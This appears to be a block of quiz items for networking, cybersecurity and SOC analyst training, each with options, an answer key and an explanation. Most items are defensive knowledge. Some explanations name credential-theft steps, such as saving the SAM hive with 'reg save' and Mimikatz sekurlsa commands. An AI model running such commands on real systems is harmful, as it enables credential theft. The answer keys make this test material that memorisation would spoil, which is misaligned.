  {id:242,cat:"networking",diff:"advanced",q:"What does IS-IS use instead of IP for routing updates?",opts:["UDP","TCP","Its own Layer 2 PDUs (CLNPs)","ICMP"],ans:2,exp:"IS-IS runs directly over Layer 2 using ISO CLNPs — it doesn't use IP. This makes it immune to IP-based attacks targeting routing protocols."},
  {id:243,cat:"networking",diff:"advanced",q:"What is a BGP route reflector?",opts:["A device that mirrors BGP traffic for monitoring","A BGP peer that redistributes routes to other iBGP peers without full mesh","A firewall inspecting BGP updates","A BGP route summarization device"],ans:1,exp:"Route reflectors eliminate the iBGP full-mesh requirement. They redistribute iBGP routes to clients, reducing the number of required peering sessions in large networks."},
  {id:244,cat:"networking",diff:"advanced",q:"What is TCP timestamp option used for and how is it abused?",opts:["Measures RTT and enables PAWS — abused to fingerprint OS uptime and kernel version","Authenticates TCP connections — abused to bypass NIDS","Indicates packet urgency — abused in RST injection","Carries session keys — abused in MITM attacks"],ans:0,exp:"TCP timestamps measure RTT and prevent wrapped sequence numbers. Attackers use them for OS fingerprinting and uptime estimation, revealing patch status."},
  {id:245,cat:"networking",diff:"advanced",q:"What does 'Black hole routing' accomplish in DDoS mitigation?",opts:["Drops all traffic at the ISP level to a targeted IP","Encrypts DDoS traffic before it reaches the target","Redirects DDoS traffic to a scrubbing center","Reroutes traffic through a secondary ISP"],ans:0,exp:"Black hole routing (RTBH) drops all traffic destined for a victimized IP at the ISP edge, sacrificing that IP to protect the rest of the network."},
  {id:246,cat:"networking",diff:"advanced",q:"What is a TCP SYN-ACK amplification attack?",opts:["Sending many SYN packets with a spoofed source IP to flood the victim with SYN-ACK responses","Modifying TCP ACK numbers to hijack sessions","Overflowing the target's SYN queue with half-open connections","Forging ACK packets to bypass firewalls"],ans:0,exp:"Attacker sends SYN with victim's spoofed IP. Servers reply SYN-ACK to the victim — amplifying small packets into flood. Related to SYN reflection/amplification DDoS."},
  {id:247,cat:"networking",diff:"advanced",q:"What is Equal-Cost Multi-Path (ECMP) routing?",opts:["Routing traffic via the path with the lowest metric only","Distributing traffic across multiple paths with equal cost simultaneously","A failover mechanism activating a backup path","Load balancing at Layer 4 using port hashing"],ans:1,exp:"ECMP forwards traffic across multiple equal-cost paths simultaneously, providing both load balancing and redundancy."},
  {id:248,cat:"networking",diff:"advanced",q:"What vulnerability does DHCP snooping protect against?",opts:["ARP spoofing","Rogue DHCP servers issuing malicious gateway/DNS settings","MAC flooding","DNS cache poisoning"],ans:1,exp:"DHCP Snooping restricts DHCP replies to trusted ports only, blocking rogue DHCP servers that could redirect traffic through attacker-controlled gateways."},
  {id:249,cat:"networking",diff:"advanced",q:"What is Dynamic ARP Inspection (DAI) used for?",opts:["Encrypts ARP traffic","Validates ARP packets against DHCP snooping binding table to prevent spoofing","Blocks ARP broadcasts entirely","Monitors ARP for performance metrics"],ans:1,exp:"DAI checks ARP packets against the DHCP snooping binding table. ARP replies not matching a valid IP-MAC-port binding are dropped, blocking ARP poisoning."},
  {id:250,cat:"networking",diff:"advanced",q:"What is an AS confederation in BGP?",opts:["A group of ISPs sharing a common routing policy","Dividing a large AS into sub-ASes to reduce iBGP complexity while appearing as one AS externally","A BGP community for traffic engineering","Multiple ASes participating in the same IGP"],ans:1,exp:"BGP confederations split large ASes into sub-ASes with eBGP between them internally but appearing as a single AS externally — reducing iBGP full-mesh complexity."},

  // ── CYBERSECURITY BASIC B3 ──
  {id:251,cat:"cybersecurity",diff:"basic",q:"What is a digital certificate used for?",opts:["Encrypting hard drives","Binding a public key to an identity via a trusted authority","Signing executable code only","Storing passwords securely"],ans:1,exp:"A digital certificate binds a public key to an entity's identity, signed by a trusted Certificate Authority (CA). Used in TLS, code signing, and authentication."},
  {id:252,cat:"cybersecurity",diff:"basic",q:"What does PKI stand for?",opts:["Private Key Infrastructure","Public Key Infrastructure","Packet Key Index","Protocol Keying Interface"],ans:1,exp:"PKI (Public Key Infrastructure) is the framework of CAs, certificates, and policies enabling trustworthy public key cryptography."},
  {id:253,cat:"cybersecurity",diff:"basic",q:"What is the difference between symmetric and asymmetric encryption?",opts:["Symmetric is stronger; asymmetric is faster","Symmetric uses one shared key; asymmetric uses a key pair","Symmetric encrypts data; asymmetric encrypts keys only","Symmetric is for data at rest; asymmetric for data in transit only"],ans:1,exp:"Symmetric: same key encrypts/decrypts (fast — AES). Asymmetric: public key encrypts, private key decrypts (slow — RSA). TLS uses both."},
  {id:254,cat:"cybersecurity",diff:"basic",q:"What is a hash function's key property?",opts:["Reversible encryption","Fixed-length output, one-way, collision-resistant","Variable length based on input","Requires a key to compute"],ans:1,exp:"Cryptographic hash functions: fixed output length, one-way (can't reverse), collision-resistant (hard to find two inputs with same hash). Used for integrity verification."},
  {id:255,cat:"cybersecurity",diff:"basic",q:"What is two-factor authentication (2FA)?",opts:["Two passwords required","One factor from two different categories (e.g., password + OTP)","Biometric plus facial recognition","Two separate login sessions"],ans:1,exp:"2FA requires two different factor types: something you know + something you have (or are). Defeats credential-only attacks."},
  {id:256,cat:"cybersecurity",diff:"basic",q:"What does 'non-repudiation' mean?",opts:["Data cannot be intercepted","Sender cannot deny sending a message (digital signatures provide this)","Data is encrypted end-to-end","Passwords cannot be reused"],ans:1,exp:"Non-repudiation ensures a sender cannot deny sending a message. Digital signatures provide this — only the private key owner could have signed it."},
  {id:257,cat:"cybersecurity",diff:"basic",q:"What is the purpose of a honeypot?",opts:["Blocking attackers at the perimeter","Luring attackers to a decoy system to detect and study their methods","Storing encrypted credentials","Filtering malicious email"],ans:1,exp:"A honeypot is a decoy system designed to attract and detect attackers. Interactions reveal attacker TTPs and provide early warning."},
  {id:258,cat:"cybersecurity",diff:"basic",q:"What is 'defense in depth'?",opts:["Using the strongest single security control","Layering multiple controls so each failure is another layer's opportunity","Defending the network perimeter only","Encrypting all data"],ans:1,exp:"Defense in depth stacks overlapping controls (firewall, AV, EDR, SIEM, training). Failure of one control is caught by another."},
  {id:259,cat:"cybersecurity",diff:"basic",q:"What is a CRL in PKI?",opts:["Certificate Registration List","Certificate Revocation List — a list of invalidated certificates","Cryptographic Rule Library","Certificate Request Log"],ans:1,exp:"A CRL (Certificate Revocation List) lists certificates revoked before their expiry date. Browsers check CRLs or OCSP to verify certificate validity."},
  {id:260,cat:"cybersecurity",diff:"basic",q:"What does 'threat actor' refer to?",opts:["A security analyst","Any individual or group that poses a cybersecurity threat","A malware sample","A vulnerability in software"],ans:1,exp:"A threat actor is any entity conducting or capable of conducting a cyberattack: nation-states, criminal groups, hacktivists, insiders, or script kiddies."},
  {id:261,cat:"cybersecurity",diff:"basic",q:"What is a vulnerability?",opts:["A confirmed active attack","A weakness in a system that could be exploited","A threat that has occurred","A missing firewall rule"],ans:1,exp:"A vulnerability is a weakness (software bug, misconfiguration, design flaw) that could be exploited by a threat actor to cause harm."},
  {id:262,cat:"cybersecurity",diff:"basic",q:"What is multi-factor authentication's advantage over passwords?",opts:["Passwords become unnecessary","A compromised password alone cannot grant access","Login is faster","It reduces password complexity requirements"],ans:1,exp:"MFA requires a second factor (OTP, biometric, hardware token) in addition to the password. Even if the password is stolen, access is denied without the second factor."},
  {id:263,cat:"cybersecurity",diff:"basic",q:"What is the CIA Triad used for?",opts:["Incident response steps","Evaluating security controls against core security goals","Classifying threat actors","Ranking vulnerability severity"],ans:1,exp:"The CIA Triad (Confidentiality, Integrity, Availability) is the fundamental model for evaluating and designing security controls."},
  {id:264,cat:"cybersecurity",diff:"basic",q:"What is spear phishing?",opts:["Broad mass phishing to any target","Targeted phishing personalized to a specific individual or organization","Voice-based phishing","A phishing attack using embedded images"],ans:1,exp:"Spear phishing is highly targeted, using personal details (name, role, recent events) to make the attack convincing. Much higher success rate than generic phishing."},
  {id:265,cat:"cybersecurity",diff:"basic",q:"What is the purpose of a security audit?",opts:["Deploying new security tools","Systematic evaluation of controls, policies, and procedures against a standard","Responding to an active incident","Training security staff"],ans:1,exp:"A security audit evaluates an organization's security posture against standards (ISO 27001, NIST, PCI-DSS), identifying gaps and compliance failures."},

  // ── CYBERSECURITY INTERMEDIATE B3 ──
  {id:266,cat:"cybersecurity",diff:"intermediate",q:"What is XXE (XML External Entity) injection?",opts:["JavaScript injection via XML fields","Abusing XML parsers to read local files or make internal network requests via external entity references","SQL injection through XML data","Overflowing XML buffer to execute code"],ans:1,exp:"XXE exploits XML parsers that process external entity references — attackers define entities pointing to local files (/etc/passwd) or internal services."},
  {id:267,cat:"cybersecurity",diff:"intermediate",q:"What is a pass-the-cookie attack?",opts:["Stealing cookies via XSS then impersonating the user session","Encrypting cookies to bypass CSRF protection","Forging cookie values with known secrets","Injecting cookies into HTTP headers"],ans:0,exp:"Pass-the-cookie steals session cookies (via XSS, network interception, or malware) and replays them to impersonate the user — bypassing MFA if sessions are not bound."},
  {id:268,cat:"cybersecurity",diff:"intermediate",q:"What is a man-in-the-browser (MitB) attack?",opts:["ARP poisoning inside a network","Malware in the browser that modifies transactions after the user authenticates","DNS hijacking to redirect traffic","A proxy intercepting HTTPS traffic"],ans:1,exp:"MitB malware hooks browser APIs — it can read and modify web transactions after authentication. Bypasses TLS since manipulation happens inside the browser."},
  {id:269,cat:"cybersecurity",diff:"intermediate",q:"What is subdomain takeover?",opts:["DNS hijacking of a TLD","Registering an abandoned subdomain that still has a DNS CNAME record pointing to it","Gaining admin access to a subdomain app","Enumerating subdomains via brute force"],ans:1,exp:"Subdomain takeover: a CNAME still points to a third-party service whose account was deleted. Attacker registers that service account and controls the subdomain."},
  {id:270,cat:"cybersecurity",diff:"intermediate",q:"What is a logic bomb?",opts:["Malware that self-replicates","Code that executes a malicious payload when a specific condition is met (date, user action)","A botnet command-and-control mechanism","A polymorphic virus"],ans:1,exp:"A logic bomb triggers malicious code when conditions are met (e.g., if employee account is deleted, delete all files). Often planted by malicious insiders."},
  {id:271,cat:"cybersecurity",diff:"intermediate",q:"What is the purpose of code obfuscation?",opts:["Improving code performance","Making code difficult to read/analyze to hinder reverse engineering and evade detection","Encrypting source code before distribution","Removing unused functions from code"],ans:1,exp:"Obfuscation makes code hard to reverse-engineer: variable renaming, dead code, encoding strings. Malware uses it to evade signature-based AV."},
  {id:272,cat:"cybersecurity",diff:"intermediate",q:"What is a zero-trust architecture?",opts:["No perimeter firewall is used","Never trust, always verify — every access request is authenticated regardless of network location","Restricting access to zero users by default","A network with no internal traffic allowed"],ans:1,exp:"Zero Trust assumes no implicit trust based on network location. Every request (even internal) is verified: identity, device health, least-privilege access."},
  {id:273,cat:"cybersecurity",diff:"intermediate",q:"What is OSINT used for in security?",opts:["Scanning internal networks","Gathering intelligence from public sources for reconnaissance or threat research","Encrypting sensitive data","Monitoring internal user activity"],ans:1,exp:"OSINT (Open Source Intelligence) collects public information: social media, WHOIS, Shodan, GitHub, job postings. Used by attackers for recon and defenders for threat intel."},
  {id:274,cat:"cybersecurity",diff:"intermediate",q:"What does 'indicator of attack' (IOA) differ from IOC in?",opts:["IOA covers post-breach artifacts; IOC covers pre-breach","IOA focuses on attacker behavior patterns; IOC focuses on forensic artifacts from past compromise","IOA is used only by threat intel; IOC by SOC only","They are the same concept"],ans:1,exp:"IOA = behavioral evidence of an in-progress attack. IOC = artifact proving breach occurred. IOAs are more proactive — detecting attacks before compromise is complete."},
  {id:275,cat:"cybersecurity",diff:"intermediate",q:"What is an insider threat?",opts:["An external attacker mimicking an insider","A current/former employee or contractor who misuses access to cause harm","A phishing attack targeting executives","A malicious supply chain vendor"],ans:1,exp:"Insider threats are current/former employees, contractors, or partners who misuse legitimate access — either maliciously (sabotage, theft) or accidentally (negligence)."},
  {id:276,cat:"cybersecurity",diff:"intermediate",q:"What is data exfiltration?",opts:["Deleting sensitive data from a system","Unauthorized transfer of sensitive data to an external destination","Encrypting data for ransomware","Overwriting data to prevent recovery"],ans:1,exp:"Data exfiltration is the unauthorized copying, transfer, or retrieval of data from an organization. Methods include DNS tunneling, HTTPS C2, email, USB, and cloud storage."},
  {id:277,cat:"cybersecurity",diff:"intermediate",q:"What is threat intelligence used for?",opts:["Replacing SIEM alerts","Contextualizing threats with adversary TTPs, IOCs, and intent to improve detection and response","Automating vulnerability patching","Scanning networks for open ports"],ans:1,exp:"Threat intelligence contextualizes attacks: who is attacking, how, and why. Used to tune detections, prioritize patches, and proactively hunt for adversary activity."},
  {id:278,cat:"cybersecurity",diff:"intermediate",q:"What is a fileless malware attack?",opts:["Malware with no command-and-control","Malware that runs entirely in memory using legitimate OS tools — no executable file written to disk","A rootkit hiding its files on disk","Malware that deletes itself after execution"],ans:1,exp:"Fileless malware (PowerShell, WMI, macro) runs in memory using legitimate tools — no executable on disk. Evades file-based AV. Detected via memory analysis and behavioral EDR."},
  {id:279,cat:"cybersecurity",diff:"intermediate",q:"What is a rogue access point?",opts:["A misconfigured legitimate AP","An unauthorized wireless AP installed to intercept traffic or provide attacker access","A honeypot AP for detection","A wireless AP with outdated firmware"],ans:1,exp:"A rogue AP is unauthorized: attacker-placed to intercept wireless traffic, or an employee's personal AP bypassing security controls."},
  {id:280,cat:"cybersecurity",diff:"intermediate",q:"What is an evil twin attack?",opts:["Cloning a website for phishing","A fake wireless AP mimicking a legitimate one to intercept traffic via MITM","A Bluetooth impersonation attack","A DNS spoofing variant"],ans:1,exp:"Evil twin creates a fake AP with the same SSID as a legitimate one. Clients connect automatically — attacker intercepts all traffic in a MITM position."},

  // ── CYBERSECURITY ADVANCED B3 ──
  {id:281,cat:"cybersecurity",diff:"advanced",q:"What is a type confusion vulnerability?",opts:["Confusing variable types causing incorrect access control checks","A bug where a program uses an object as the wrong type — can corrupt memory and enable code execution","Mixing signed and unsigned integers to bypass bounds checks","A race condition between type assignment and usage"],ans:1,exp:"Type confusion occurs when code uses an object as a different type than it was created as. Attackers craft inputs that trigger misinterpretation, often enabling code execution."},
  {id:282,cat:"cybersecurity",diff:"advanced",q:"What is a TOCTOU (Time-of-Check to Time-of-Use) vulnerability?",opts:["Timing-based brute force bypass","Race condition between when a resource is checked and when it is used — attacker swaps resource in between","A side-channel attack using timing to infer secrets","A cache timing attack on cryptographic operations"],ans:1,exp:"TOCTOU: code checks a condition (e.g., file permissions) then uses the resource. Attacker swaps the resource between check and use. Common in filesystems and auth flows."},
  {id:283,cat:"cybersecurity",diff:"advanced",q:"What is certificate transparency (CT)?",opts:["Logging all TLS keys for government access","A public append-only log of all issued TLS certificates enabling detection of misissued/rogue certs","A method for revoking certificates faster than CRL","A cryptographic proof that a cert hasn't changed"],ans:1,exp:"CT logs all issued certificates publicly. Website owners can monitor CT logs to detect unauthorized certificates for their domains (e.g., via domain monitoring services)."},
  {id:284,cat:"cybersecurity",diff:"advanced",q:"What is the purpose of HSTS (HTTP Strict Transport Security)?",opts:["Forces browsers to use HTTP only","Instructs browsers to use HTTPS only for a domain — prevents SSL stripping","Encrypts HTTP cookies server-side","Adds a security layer on top of HTTPS"],ans:1,exp:"HSTS tells browsers to always use HTTPS for a domain, preventing SSL stripping attacks where an attacker downgrades HTTPS to HTTP."},
  {id:285,cat:"cybersecurity",diff:"advanced",q:"What is a padding oracle attack?",opts:["Guessing AES block size from error messages","Exploiting padding error messages to decrypt ciphertext without the key","Timing attack on HMAC validation","Differential attack on block cipher rounds"],ans:1,exp:"Padding oracle uses an encryption system's padding validation responses (valid/invalid) as an oracle to iteratively decrypt ciphertext — famous in CBC mode attacks."},
  {id:286,cat:"cybersecurity",diff:"advanced",q:"What is kernel exploitation used for?",opts:["Gaining root/SYSTEM privileges from a lower-privilege process","Installing drivers on end-user machines","Debugging kernel modules","Creating virtual machine escape exploits"],ans:0,exp:"Kernel exploits escalate from user mode to kernel mode (ring 0), achieving unrestricted system control. Used after initial access to disable security tools and achieve persistence."},
  {id:287,cat:"cybersecurity",diff:"advanced",q:"What is a heap overflow?",opts:["Overflowing a stack buffer to overwrite the return address","Writing past the end of a heap allocation to corrupt adjacent heap metadata or objects","A denial-of-service via memory exhaustion","Overflowing an integer in heap size calculation"],ans:1,exp:"Heap overflow writes past a heap buffer boundary, corrupting adjacent heap structures or objects — can be exploited to redirect execution or achieve arbitrary write."},
  {id:288,cat:"cybersecurity",diff:"advanced",q:"What is an OAuth 2.0 authorization code interception attack?",opts:["Stealing the client secret from source code","Intercepting the auth code during redirect to exchange it for tokens without the attacker needing credentials","Brute-forcing the OAuth token endpoint","Session fixation on the OAuth state parameter"],ans:1,exp:"If OAuth redirect URIs are unvalidated, attackers intercept the authorization code in the redirect and exchange it for tokens. Mitigated by PKCE and strict redirect URI validation."},
  {id:289,cat:"cybersecurity",diff:"advanced",q:"What is DNS cache poisoning?",opts:["Flooding DNS with recursive queries","Injecting malicious records into a resolver's cache to redirect domains to attacker IPs","Hijacking DNS at the registrar level","Exploiting DNS zone transfer to modify records"],ans:1,exp:"DNS cache poisoning injects forged DNS responses so resolvers cache attacker-controlled IPs. Clients querying the resolver get redirected. Mitigated by DNSSEC and DNS-over-HTTPS."},
  {id:290,cat:"cybersecurity",diff:"advanced",q:"What is a Skeleton Key malware in Active Directory?",opts:["A backdoor account on every domain controller","A DC rootkit patching LSASS to accept a master password for any domain account without changing legitimate passwords","A tool cloning all service account credentials","A DCShadow technique targeting KRBTGT"],ans:1,exp:"Skeleton Key (Mimikatz) patches LSASS on DCs to accept a hardcoded master password for any account. Original passwords still work. Restarts clear it — only in-memory."},

  // ── SOC L1 BASIC B3 ──
  {id:291,cat:"soc_l1",diff:"basic",q:"What does 'mean time to detect' (MTTD) measure?",opts:["Time to patch a vulnerability","Average time between compromise and detection","Time to resolve an incident","Time to deploy a new security tool"],ans:1,exp:"MTTD measures average time from a security event occurring to detection. Lower MTTD = better detection capability. Industry goal is minutes, not days."},
  {id:292,cat:"soc_l1",diff:"basic",q:"What does 'mean time to respond' (MTTR) measure?",opts:["Time from detection to full incident resolution","Time from patch release to deployment","Time for a rule to process a log event","Time for backup restoration"],ans:0,exp:"MTTR measures average time from incident detection to resolution. Lower MTTR = faster recovery. Critical metric for SOC performance and SLA tracking."},
  {id:293,cat:"soc_l1",diff:"basic",q:"What is log retention used for in security?",opts:["Reducing storage costs","Enabling investigation of incidents that may have occurred weeks or months ago","Improving SIEM performance","Tracking user login counts"],ans:1,exp:"Log retention enables forensic investigation of incidents long after they occurred. Regulations often mandate minimum retention (e.g., 1 year for PCI-DSS, 6 months minimum for HIPAA)."},
  {id:294,cat:"soc_l1",diff:"basic",q:"What Windows Event ID indicates an account was locked out?",opts:["4624","4625","4740","4720"],ans:2,exp:"Event 4740 = account lockout. Repeated 4625 failures precede it. Targeted accounts in rapid succession = credential spray or brute force."},
  {id:295,cat:"soc_l1",diff:"basic",q:"What Windows Event ID indicates a user was added to a privileged group?",opts:["4720","4728","4624","4648"],ans:1,exp:"Event 4728 = member added to a security-enabled global group (e.g., Domain Admins). Unexpected additions to privileged groups = critical alert."},
  {id:296,cat:"soc_l1",diff:"basic",q:"What is a security runbook?",opts:["A vendor security manual","Documented procedures for a specific routine security task (e.g., daily log review)","A list of all security incidents","The incident response policy document"],ans:1,exp:"A runbook documents routine task steps. A playbook handles incident response. Runbooks ensure consistent execution of tasks like log review or patch verification."},
  {id:297,cat:"soc_l1",diff:"basic",q:"What does NetFlow data help analysts detect?",opts:["Malware signatures on endpoints","Anomalous traffic patterns, lateral movement, and data exfiltration without full packet capture","Application-layer attacks","Unauthorized software installations"],ans:1,exp:"NetFlow records conversation metadata — who talked to whom, how much data, when. Detects anomalies: beaconing, port scans, large exfiltration, lateral movement."},
  {id:298,cat:"soc_l1",diff:"basic",q:"What is post-incident review (PIR) used for?",opts:["Notifying regulators after a breach","Analyzing what happened and how to improve after an incident is resolved","Billing clients for IR work","Collecting metrics for SIEM performance"],ans:1,exp:"PIR (lessons learned) analyzes the incident timeline, root cause, detection gap, and improvement actions. Prevents recurrence."},
  {id:299,cat:"soc_l1",diff:"basic",q:"What is the first phase of the NIST incident response lifecycle?",opts:["Detection","Containment","Preparation","Eradication"],ans:2,exp:"NIST 800-61 starts with Preparation: policies, tools, training, playbooks — before incidents occur. You can't respond well without preparation."},
  {id:300,cat:"soc_l1",diff:"basic",q:"What does Windows Event ID 4648 indicate?",opts:["Failed NTLM auth","Logon using explicit credentials (e.g., RunAs or PtH)","New account created","Audit log cleared"],ans:1,exp:"Event 4648 fires when explicit credentials are used (RunAs, Mimikatz sekurlsa::pth, PsExec). Lateral movement often generates a chain of 4648 events."},

  // ── SOC L1 INTERMEDIATE B3 ──
  {id:301,cat:"soc_l1",diff:"intermediate",q:"SCENARIO: A user opens an attachment and you see: explorer.exe → winword.exe → cmd.exe → powershell.exe -enc [base64]. What kill chain stage is this?",opts:["Reconnaissance","Delivery and Execution","Privilege Escalation","Actions on Objectives"],ans:1,exp:"Email phishing (Delivery) → user opened Word doc (Execution) → macro spawned cmd/PowerShell = T1566 + T1204 + T1059. Isolate immediately."},
  {id:302,cat:"soc_l1",diff:"intermediate",q:"What does the LogonType 10 in Windows events indicate?",opts:["Interactive local logon","Remote interactive (RDP) logon","Network logon via SMB","Scheduled task logon"],ans:1,exp:"LogonType 10 = RemoteInteractive = RDP session. Unexpected RDP logons (especially after hours or from new IPs) require immediate investigation."},
  {id:303,cat:"soc_l1",diff:"intermediate",q:"You see repeated outbound DNS TXT record queries with 200-character subdomains. What does this indicate?",opts:["DNSSEC validation","DNS tunneling data exfiltration or C2","Normal CDN traffic","Legitimate email delivery validation"],ans:1,exp:"Long subdomains in DNS TXT queries = DNS tunneling. Data is encoded in subdomain labels. Tools like iodine and dnscat2 use this pattern."},
  {id:304,cat:"soc_l1",diff:"intermediate",q:"SCENARIO: A helpdesk ticket says 'My antivirus is disabled and I can't re-enable it.' This coincides with an alert about a new service installed. What happened?",opts:["Antivirus license expired","Ransomware pre-staging — AV disabled before file encryption begins","Windows Update conflict","Driver incompatibility"],ans:1,exp:"Disabled AV + new service = ransomware pre-staging. Attackers disable security tools before deploying the encryptor. Isolate immediately, check for lateral movement to file servers."},
  {id:305,cat:"soc_l1",diff:"intermediate",q:"What is the key difference between eradication and recovery in IR?",opts:["Eradication removes the threat; recovery restores systems to normal operation","Eradication is for malware; recovery is for data loss","Eradication is optional; recovery is mandatory","They are the same phase"],ans:0,exp:"Eradication: remove all malware, close entry points. Recovery: restore systems/services to operation. Both must complete before closing the incident."},
  {id:306,cat:"soc_l1",diff:"intermediate",q:"What does Windows Event ID 4720 followed by 4732 indicate together?",opts:["Account creation followed by password change","New account created then added to local Administrators group — a persistence chain","Domain join event followed by group assignment","User account enabled after lockout"],ans:1,exp:"4720 (account created) + 4732 (added to local Administrators) = attacker created a backdoor admin account. Both events in quick succession = persistence mechanism."},
  {id:307,cat:"soc_l1",diff:"intermediate",q:"What does the presence of 'Invoke-WebRequest' or 'iwr' in PowerShell logs indicate?",opts:["Legitimate Windows admin activity","Possible download of remote payload (T1105) — investigate the destination URL","System health check","Windows Update process"],ans:1,exp:"PowerShell Invoke-WebRequest = download command. If destination is unknown/external: likely T1105 (Ingress Tool Transfer). Check domain reputation and the downloaded content."},
  {id:308,cat:"soc_l1",diff:"intermediate",q:"SCENARIO: An employee reports their email sent messages they didn't write. No forwarding rule exists. What do you check first?",opts:["Reboot the email server","Check SIEM for logins from the account — look for impossible travel, new device, or off-hours access indicating account compromise","Disable the email account immediately without investigation","Check for email client plugins"],ans:1,exp:"Sent emails from a compromised account = Business Email Compromise setup or account takeover. Check login audit logs for unauthorized access before any remediation."},
  {id:309,cat:"soc_l1",diff:"intermediate",q:"What is the purpose of SIEM correlation rules?",opts:["Store logs from security devices","Link multiple events to detect attack patterns that individual alerts would miss","Encrypt log data in transit","Generate executive-level compliance reports"],ans:1,exp:"Correlation rules combine events across sources. E.g., failed logins from IP X + successful login from IP X = brute force success. Individual events are normal; the combination is suspicious."},
  {id:310,cat:"soc_l1",diff:"intermediate",q:"What should you do when a SIEM rule fires on every occurrence of a common application?",opts:["Disable the rule permanently","Tune the rule: add exceptions for known-good baselines, reducing false positives","Ignore all subsequent alerts from that rule","Escalate every alert to L2"],ans:1,exp:"Rule tuning adds context (whitelisted applications, known-good IPs) to reduce false positives while keeping true positive detection. Never disable blindly."},

  // ── SOC L2 INTERMEDIATE B3 ──
  {id:311,cat:"soc_l2",diff:"intermediate",q:"What does Sysmon Event ID 3 record?",opts:["Process creation","Network connections initiated by processes — including remote IP, port, and process name","DLL loads","Driver installations"],ans:1,exp:"Sysmon Event 3 = network connection. Records: process, source IP/port, destination IP/port, protocol. Critical for detecting C2 beaconing and lateral movement."},
  {id:312,cat:"soc_l2",diff:"intermediate",q:"What is living-off-the-land (LotL) binaries (LOLBins)?",opts:["Portable hacking tools dropped on disk","Legitimate OS binaries abused for malicious purposes to blend in and evade detection","Custom malware mimicking system files","Memory-resident malware with no disk presence"],ans:1,exp:"LOLBins: certutil, mshta, regsvr32, wmic, rundll32, msiexec — legitimate OS tools abused for download, execution, and evasion. Hard to detect since tools are trusted."},
  {id:313,cat:"soc_l2",diff:"intermediate",q:"What is a Cobalt Strike malleable C2 profile used for?",opts:["Creating custom Beacon payloads","Disguising C2 traffic to mimic legitimate services (e.g., Google, Office365) to evade network detection","Configuring post-exploitation modules","Encrypting lateral movement traffic"],ans:1,exp:"Malleable C2 profiles customize Beacon's network traffic — HTTP headers, URIs, user agents — to mimic legitimate services, bypassing network-based detection."},
  {id:314,cat:"soc_l2",diff:"intermediate",q:"What does Volatility's 'pslist' vs 'pstree' reveal?",opts:["pslist shows registry; pstree shows processes","pslist shows all processes sequentially; pstree shows parent-child relationships revealing suspicious parent-child chains","pslist is for 32-bit; pstree for 64-bit","Both show the same data"],ans:1,exp:"pslist lists all processes. pstree shows parent-child relationships. Attackers often create processes with unusual parents (e.g., svchost.exe spawning cmd.exe)."},
  {id:315,cat:"soc_l2",diff:"intermediate",q:"What is a Windows prefetch file used for forensically?",opts:["Stores recently accessed URLs","Records executable name, run count, last run time, and files accessed — proves a program ran even if deleted","Stores last 10 commands run in PowerShell","Records installed applications"],ans:1,exp:"Prefetch files prove execution: name, run count, timestamps, files accessed. Even after malware is deleted, prefetch artifacts confirm it ran."},
  {id:316,cat:"soc_l2",diff:"intermediate",q:"What is ShimCache (AppCompatCache) used for forensically?",opts:["Stores DLL load order","Records executable metadata (path, size, last modified) for application compatibility — proves file existence even if deleted","Logs all application crashes","Stores Windows Update history"],ans:1,exp:"ShimCache (AppCompatCache) records every executable Windows checked for compatibility — path, size, timestamp. Proves a file existed and was touched by the OS even post-deletion."},
  {id:317,cat:"soc_l2",diff:"intermediate",q:"What is the purpose of memory forensics in IR?",opts:["Recovering deleted files from disk","Extracting running processes, network connections, injected code, and credentials from RAM","Analyzing file system for malware persistence","Recovering encrypted ransomware keys from disk"],ans:1,exp:"Memory forensics extracts: running processes, active network connections, loaded DLLs, injected code, encryption keys, and credentials — all in RAM, not on disk."},
  {id:318,cat:"soc_l2",diff:"intermediate",q:"What is Rubeus used for?",opts:["Network scanning and enumeration","Kerberos-based attacks: Kerberoasting, AS-REP Roasting, Pass-the-Ticket, Golden/Silver Ticket forging","Windows privilege escalation via local exploits","Active Directory enumeration via LDAP"],ans:1,exp:"Rubeus is a C# toolset for Kerberos attacks: Kerberoasting, AS-REP Roasting, PtT, ticket harvesting, and Golden/Silver Ticket creation."},
  {id:319,cat:"soc_l2",diff:"intermediate",q:"What does the 'netscan' plugin do in Volatility?",opts:["Lists network interfaces","Finds all active and recently closed network connections from memory — including hidden connections","Scans for malicious network signatures","Lists all installed network drivers"],ans:1,exp:"Volatility netscan scans memory for network connection structures, revealing active TCP/UDP connections including those hidden by rootkits that manipulate kernel structures."},
  {id:320,cat:"soc_l2",diff:"intermediate",q:"What is a dropper malware component?",opts:["Ransomware final payload","A small first-stage program that downloads and executes a larger malware payload","The persistence mechanism","The network communication module"],ans:1,exp:"A dropper is stage-1 malware: delivered via phishing, it downloads the main payload (RAT, ransomware, Beacon). Keeps initial file small and less detectable."},
  {id:321,cat:"soc_l2",diff:"intermediate",q:"What Windows registry hive contains NTLM hashes for local accounts?",opts:["HKLM\\SYSTEM","SAM (Security Account Manager)","HKLM\\SOFTWARE","HKCU\\Security"],ans:1,exp:"Local NTLM hashes are in the SAM hive, encrypted with SYSKEY. Attackers use 'reg save HKLM\\SAM' or VSS to extract it. Combined with SYSTEM hive, hashes can be decrypted."},
  {id:322,cat:"soc_l2",diff:"intermediate",q:"What is token impersonation and which privilege enables it?",opts:["Kernel token manipulation — requires SeLoadDriverPrivilege","Stealing a process token to assume its identity — requires SeImpersonatePrivilege","Creating new tokens — requires SeCreateTokenPrivilege","Adding privileges to a token — requires SeTakeOwnershipPrivilege"],ans:1,exp:"SeImpersonatePrivilege allows a process to impersonate another token. Services (IIS, SQL Server) often have it — Potato attacks exploit this to escalate to SYSTEM."},

  // ── SOC L2 ADVANCED B3 ──
  {id:323,cat:"soc_l2",diff:"advanced",q:"What is the LSASS protection mechanism 'RunAsPPL'?",opts:["Logs all LSASS access attempts","Protected Process Light classification prevents non-PPL processes (including admin tools) from reading LSASS memory","Encrypts LSASS memory at rest","Blocks LSASS network connections"],ans:1,exp:"RunAsPPL marks LSASS as Protected Process Light — only PPL-signed processes can open it. Blocks Mimikatz's standard sekurlsa::logonpasswords. Bypassed via kernel driver exploits (BYOVD)."},
  {id:324,cat:"soc_l2",diff:"advanced",q:"What is the 'Potato' family of attacks?",opts:["A set of hash-cracking tools","Local privilege escalation exploiting SeImpersonatePrivilege to escalate from service account to SYSTEM","A set of AD enumeration tools","Lateral movement via SMB pipe abuse"],ans:1,exp:"Potato attacks (Hot Potato, Juicy Potato, Sweet Potato) exploit SeImpersonatePrivilege held by service accounts to impersonate the SYSTEM token — instant SYSTEM escalation from service-level access."},
